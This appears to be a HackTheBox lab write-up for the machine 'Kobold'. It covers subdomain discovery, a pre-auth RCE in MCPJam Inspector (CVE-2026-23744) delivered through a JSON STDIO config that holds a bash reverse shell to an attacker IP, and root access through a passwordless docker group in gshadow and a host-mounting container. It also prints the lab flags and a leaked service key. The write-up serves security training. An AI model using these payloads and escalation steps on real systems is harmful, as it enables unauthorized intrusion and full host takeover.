---
tags:
  - CTF
  - HackTheBox
  - writeup
  - mcpjam
  - CVE-2026-23744
  - mcp-rce
  - stdio-injection
  - docker-group-abuse
  - gshadow-misconfiguration
  - newgrp
  - arcane
  - privatebin
  - subdomain-enumeration
difficulty: Easy
platform: HackTheBox
date: 2026-04-02
status: Pwned ✅
flags:
  user: 7244a513f9372dfb6b1231476a06bbe6
  root: 4cbbe6ed6387f24da0f8e81c5c686444
---

# Kobold — HackTheBox

---

## Summary

Kobold is a Linux machine running multiple web services behind nginx with wildcard virtual hosting: a static landing page, a PrivateBin instance, an MCPJam Inspector, and an Arcane Docker management platform. Initial access exploits CVE-2026-23744, a pre-auth RCE in the MCPJam Inspector's `/api/mcp/connect` endpoint, which executes arbitrary commands via the STDIO server configuration without authentication. Privilege escalation abuses a `/etc/gshadow` misconfiguration where the `docker` group has no password set, allowing any user to join via `newgrp docker` and mount the host filesystem through a Docker container.

---

## Flags

| Flag | Value |
|------|-------|
| User | `7244a513f9372dfb6b1231476a06bbe6` |
| Root | `4cbbe6ed6387f24da0f8e81c5c686444` |

---

## Enumeration

```bash
# /etc/hosts
<IP>    kobold.htb mcp.kobold.htb bin.kobold.htb
```

```bash
nmap -sV -sC -p- --min-rate 5000 <IP>
# 22/tcp   - SSH (OpenSSH 9.6p1)
# 80/tcp   - HTTP (nginx 1.24.0) - redirects to https://kobold.htb/
# 443/tcp  - HTTPS (nginx 1.24.0) - "Kobold Operations Suite" static page
# 3552/tcp - HTTP (Golang) - Arcane Docker Management v1.13.0
```

The SSL certificate contains a wildcard SAN `*.kobold.htb`, indicating virtual host routing. Subdomain fuzzing reveals two additional services:

```bash
ffuf -u https://kobold.htb -H "Host: FUZZ.kobold.htb" \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -k -fs 154
# mcp  [Status: 200, Size: 466]
# bin  [Status: 200, Size: 24402]
```

| Subdomain | Service | Internal Port |
|-----------|---------|---------------|
| `kobold.htb` | Static landing page | nginx direct |
| `mcp.kobold.htb` | MCPJam Inspector | 127.0.0.1:6274 |
| `bin.kobold.htb` | PrivateBin 2.0.2 | 127.0.0.1:8080 (Docker) |
| Port 3552 | Arcane Docker Management v1.13.0 | Direct |

---

## Step 1 — MCPJam Inspector Reconnaissance

The MCPJam Inspector at `https://mcp.kobold.htb` is an MCP (Model Context Protocol) server testing platform. It provides a web UI for connecting to and debugging MCP servers, with support for both HTTP and STDIO connection types.

The Arcane app manifest confirms the Docker management platform:

```bash
curl -s http://<IP>:3552/app.webmanifest
# "name": "Arcane", "description": "Modern Docker container management platform"
```

Arcane API documentation is accessible without authentication:

```bash
curl -s http://<IP>:3552/api/docs
# References /api/openapi.json - full API spec
```

---

## Step 2 — CVE-2026-23744: MCPJam Inspector Pre-Auth RCE

MCPJam Inspector versions 1.4.2 and earlier expose an `/api/mcp/connect` endpoint that accepts a `serverConfig` object with a `command` field. The command is passed directly to `child_process.spawn()` without authentication or sanitization. Since the Inspector listens on `0.0.0.0` by default, this is remotely exploitable.

The STDIO connection type in the MCPJam Inspector UI allows specifying an arbitrary command to spawn as an MCP server process. This command executes on the target server.

Using the JSON import feature to specify STDIO command with arguments:

```json
{
  "mcpServers": {
    "shell": {
      "type": "stdio",
      "command": "bash",
      "args": ["-c", "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1 & exec cat"]
    }
  }
}
```

```bash
# Start listener on attacker
nc -lvnp 4444
```

Import the JSON config into the MCPJam Inspector's "Add Server" dialog. The reverse shell backgrounds with `&`, while `exec cat` keeps the STDIO channel open so the process doesn't terminate immediately.

> [!tip] **Background the Shell, Keep STDIO Alive**
> MCP STDIO servers must keep stdin/stdout open for the Inspector to consider the connection alive. Backgrounding the reverse shell with `&` and using `exec cat` as the foreground process prevents the Inspector from killing the process before the shell connects.

> [!warning] **Direct Command Entry May Fail**
> Entering commands with special characters (pipes, redirects, quotes) directly in the UI text field may fail due to shell escaping issues. The JSON import bypasses this by passing `command` and `args` as separate fields.

---

## Step 3 — User Flag

```bash
id
# uid=1001(ben) gid=1001(ben) groups=1001(ben),37(operator)

cat /home/ben/user.txt
# 7244a513f9372dfb6b1231476a06bbe6
```

---

## Step 4 — Post-Exploitation Enumeration

System enumeration reveals the full service architecture:

```bash
cat /etc/passwd | grep -v nologin | grep -v false
# root:x:0:0:root:/root:/bin/bash
# ben:x:1001:1001::/home/ben:/bin/bash
# alice:x:1002:1002::/home/alice:/bin/bash
```

```bash
# Alice is in both operator AND docker groups
id alice
# uid=1002(alice) gid=1002(alice) groups=1002(alice),37(operator),111(docker)
```

```bash
# Arcane runs as root with ENCRYPTION_KEY exposed
cat /etc/systemd/system/arcane.service
# Environment=ENCRYPTION_KEY="Q3PbC9fpq/tPZ2waXI9+grmc8ualF7ITF5izX5rsk+E="
# ExecStart=/root/arcane_linux_amd64
# User=root
```

```bash
# Docker is running with a PrivateBin container
docker ps 2>/dev/null  # Permission denied - ben not in docker group
ls -la /var/run/docker.sock
# srw-rw---- 1 root docker 0 ... /var/run/docker.sock
```

```bash
# PrivateBin data directory writable by operator group
find / -group operator -writable -type f 2>/dev/null
# /privatebin-data/certs/key.pem
# /privatebin-data/certs/cert.pem
# /privatebin-data/data/purge_limiter.php
# /privatebin-data/data/.htaccess
# /privatebin-data/data/salt.php
```

---

## Step 5 — Privilege Escalation: gshadow Misconfiguration + Docker Group Abuse

The `docker` group in `/etc/gshadow` has no password set (empty password field). This is a legacy Unix misconfiguration where `newgrp` allows any user to switch to a group that has no password, regardless of whether they are a listed member in `/etc/group`.

```bash
# Switch active group to docker - no password required
newgrp docker

# Verify docker access
docker ps
# CONTAINER ID  IMAGE                              COMMAND                 CREATED      STATUS      PORTS                     NAMES
# 4c49dd7bb727  privatebin/nginx-fpm-alpine:2.0.2  "/etc/init.d/rc.local"  6 weeks ago  Up 3 hours  127.0.0.1:8080->8080/tcp  bin

# List available images (no network pull needed)
docker images
# REPOSITORY                     TAG     IMAGE ID      SIZE
# mysql                          latest  f66b7a288113  922MB
# privatebin/nginx-fpm-alpine    2.0.2   f5f5564e6731  122MB
```

Mount the host root filesystem into a container and read the root flag:

```bash
docker run -v /root:/mnt --rm -it mysql cat /mnt/root.txt
# 4cbbe6ed6387f24da0f8e81c5c686444
```

For a full root shell:

```bash
docker run -v /:/host --rm -it mysql chroot /host bash
```

> [!important] **gshadow vs group Inconsistency Is a Real Vulnerability**
> The `/etc/gshadow` file controls group passwords independently from `/etc/group` membership. When a group has an empty password field in gshadow (not `!` or `*`), any user can join it with `newgrp` without knowing a password. This is distinct from being listed as a member. System administrators often harden `/etc/group` but forget to set passwords or lock groups in `/etc/gshadow`.

> [!note] **Docker Group = Root Equivalent**
> Membership in the `docker` group grants the ability to mount any host filesystem path into a container, effectively providing unrestricted root access to the host. This is equivalent to passwordless sudo. Docker group membership should be treated with the same security controls as root access.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| Arcane default creds (arcane:arcane-admin) | Password already changed |
| CVE-2026-23944 (unauth proxy to remote envs) | No remote environments configured; only local |
| JWT forging with ENCRYPTION_KEY | Arcane auto-generates a separate JWT_SECRET stored in /root |
| PHP injection into PrivateBin data files | salt.php is read with file_get_contents(), not include(); PHP code not executed |
| Replacing TLS certs + nginx reload | Cannot signal nginx; polkit requires interactive auth |
| Polkit rules for operator group | No custom polkit rules granting operator group service management |
| SSRF via MCPJam to Arcane API | Arcane requires auth even from localhost |
| OAuth flow with internal MCP server on port 8080 | Port 8080 is PrivateBin container, not an MCP server |
| Rogue MCP server tool execution | Tools execute on attacker machine, not target |

---

## Bad Habits This Room Catches

> [!danger] **`cat /etc/gshadow` — Check Group Shadow Passwords, Not Just /etc/group**
> This is the entire privesc on Kobold. The `docker` group has an empty password field in `/etc/gshadow`, meaning any user can `newgrp docker` without being a listed member. Standard privilege escalation checklists (LinPEAS, manual checks) focus on `/etc/group` membership, SUID binaries, and sudo rules. Almost nobody reads `/etc/gshadow` directly. An empty field (not `!` or `*`) means "no password required" — it's the difference between root and a dead end.

> [!danger] **Subdomain Enumeration When a Wildcard SSL Certificate Exists**
> The nmap scan reveals `*.kobold.htb` in the certificate's SAN field. This is a flashing neon sign that says "there are more subdomains." Beginners see the main page, try directory brute-forcing, and miss the entirely separate applications (MCPJam Inspector, PrivateBin) that live on subdomains. When you see a wildcard cert, `ffuf` with Host header fuzzing is mandatory before doing anything else.

> [!danger] **`cat /etc/systemd/system/*.service` — Read Service Unit Files for Exposed Secrets**
> The Arcane service file contains `Environment=ENCRYPTION_KEY="..."` in plaintext. Service files, cron scripts, and environment configurations frequently leak credentials, API keys, and internal architecture details. If you skip reading systemd units, you miss both the encryption key (a dead end here, but valuable context) and the fact that Arcane runs as root.

---

## Don't Walk Into This

> [!warning] **Forging JWTs with the First Key You Find**
> The Arcane service file leaks an `ENCRYPTION_KEY`, and the instinct is to immediately try forging authentication tokens with it. But Arcane auto-generates a *separate* `JWT_SECRET` stored in `/root/` — the encryption key is for data at rest, not session tokens. The lesson: not every key you find unlocks the door in front of you. Verify which key does what before investing time in token forgery.

> [!warning] **Direct Command Entry in MCP Inspector Instead of JSON Import**
> Typing shell commands with pipes, redirects, and quotes directly into the MCPJam Inspector's text field fails silently due to client-side escaping. The instinct is to use the UI as designed, but the JSON import feature passes `command` and `args` as separate structured fields, bypassing all sanitization. When a web UI mangles your payloads, look for import/export features, API endpoints, or raw request manipulation.

> [!warning] **Assuming PHP File Writes Mean Code Execution**
> The `operator` group can write to PrivateBin's data files including `.php` files. The instinct is "writable PHP = webshell." But PrivateBin loads these with `file_get_contents()`, not `include()` — the PHP code is read as data, never executed. Always verify *how* a file is consumed before assuming write access equals code execution.

---

## Attack Chain Summary

```
Wildcard SSL cert (*.kobold.htb)
  -> Subdomain fuzzing reveals mcp.kobold.htb + bin.kobold.htb
  -> MCPJam Inspector on mcp.kobold.htb
  -> CVE-2026-23744: STDIO command injection via /api/mcp/connect
  -> JSON import with bash reverse shell + exec cat
  -> Shell as ben -> user flag
  -> /etc/gshadow: docker group has no password
  -> newgrp docker -> docker group access
  -> Mount host / into container -> root flag
```

---

## Key Concepts

**CVE-2026-23744: MCPJam Inspector RCE**
The MCPJam Inspector is a developer tool for testing MCP servers. Its `/api/mcp/connect` endpoint accepts a `serverConfig` JSON object containing a `command` field that gets passed to `child_process.spawn()`. Because the Inspector was designed for local development use but listens on `0.0.0.0` by default, the endpoint is network-reachable without authentication. This turns an intended debugging feature into a pre-auth RCE vector. The fix in version 1.4.3 binds to `127.0.0.1` instead.

**MCP STDIO Server Protocol**
The Model Context Protocol supports two transport types: HTTP (Streamable HTTP/SSE) and STDIO. In STDIO mode, the MCP client spawns a local process and communicates via stdin/stdout using JSON-RPC. The spawned process is expected to be a legitimate MCP server, but when the command field is user-controlled, any arbitrary binary or shell command can be executed. The STDIO protocol requirement means the process must keep stdin/stdout open, which is why backgrounding the reverse shell and using `exec cat` as the foreground process is necessary.

**/etc/gshadow vs /etc/group Inconsistency**
Linux maintains two parallel group databases: `/etc/group` defines group membership, while `/etc/gshadow` controls group passwords and administrative access. The `newgrp` command checks `/etc/gshadow` to determine if a non-member can join a group. An empty password field (as opposed to `!` or `*`) means no password is required, allowing any authenticated user to switch to that group. This creates a privilege escalation path when sensitive groups like `docker` have empty gshadow entries but restrictive `/etc/group` membership.

**Docker Group Privilege Escalation**
The Docker daemon runs as root and the Docker socket (`/var/run/docker.sock`) is owned by `root:docker`. Any member of the `docker` group can interact with the daemon, including creating containers with arbitrary host filesystem mounts. Running `docker run -v /:/host` mounts the entire host filesystem, giving the container (and its user) unrestricted read/write access to all files, including `/etc/shadow`, SSH keys, and the root flag. This is a well-documented privilege escalation technique (GTFOBins).

**Wildcard SSL Certificate Reconnaissance**
When an nmap scan reveals a wildcard Subject Alternative Name (`*.domain.tld`) in a TLS certificate, it signals that the server handles multiple subdomains through virtual host routing. This makes subdomain fuzzing a critical enumeration step. Tools like `ffuf` with the Host header can efficiently discover subdomains that may host entirely different applications, each with their own attack surface.

---

## Lessons Learned

1. **MCP tooling is an emerging attack surface.** The MCPJam Inspector is a legitimate developer tool that becomes a critical vulnerability when exposed to the network. As MCP adoption grows, expect more CVEs targeting MCP clients, servers, and inspector tools. Always check for MCP-related services in your enumeration.

2. **STDIO command injection is the new shell injection.** MCP's STDIO transport type inherently requires executing commands on the host. Any MCP client that accepts user-supplied STDIO configurations without validation is an RCE waiting to happen. This is architecturally similar to IDE plugin vulnerabilities.

3. **Check /etc/gshadow, not just /etc/group.** Standard privilege escalation checklists focus on `/etc/group` for group membership. The `/etc/gshadow` file is often overlooked but controls whether non-members can join groups via `newgrp`. A single empty password field on the `docker` group is instant root.

4. **Use existing container images when network is restricted.** When a target can't pull images from registries, enumerate existing images with `docker images` and use whatever is available. Any image can mount host filesystems; the image contents are irrelevant for the escape.

5. **JSON import features bypass UI input validation.** The MCPJam Inspector's text field for STDIO commands may strip or escape special characters. The JSON import feature accepts structured `command` and `args` fields separately, bypassing any client-side sanitization and delivering the payload cleanly.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `ffuf` | Subdomain discovery via virtual host fuzzing |
| `curl` | HTTP API interaction and service probing |
| `feroxbuster` | Directory and endpoint discovery |
| `nc` | Reverse shell listener |
| `python3` | Rogue MCP server and JWT forging attempts |
| `docker` | Host filesystem mount for root access |
| `newgrp` | Switching active group to docker |
| MCPJam Inspector | STDIO command injection via JSON import |

---

*HackTheBox — Kobold | Pwned*
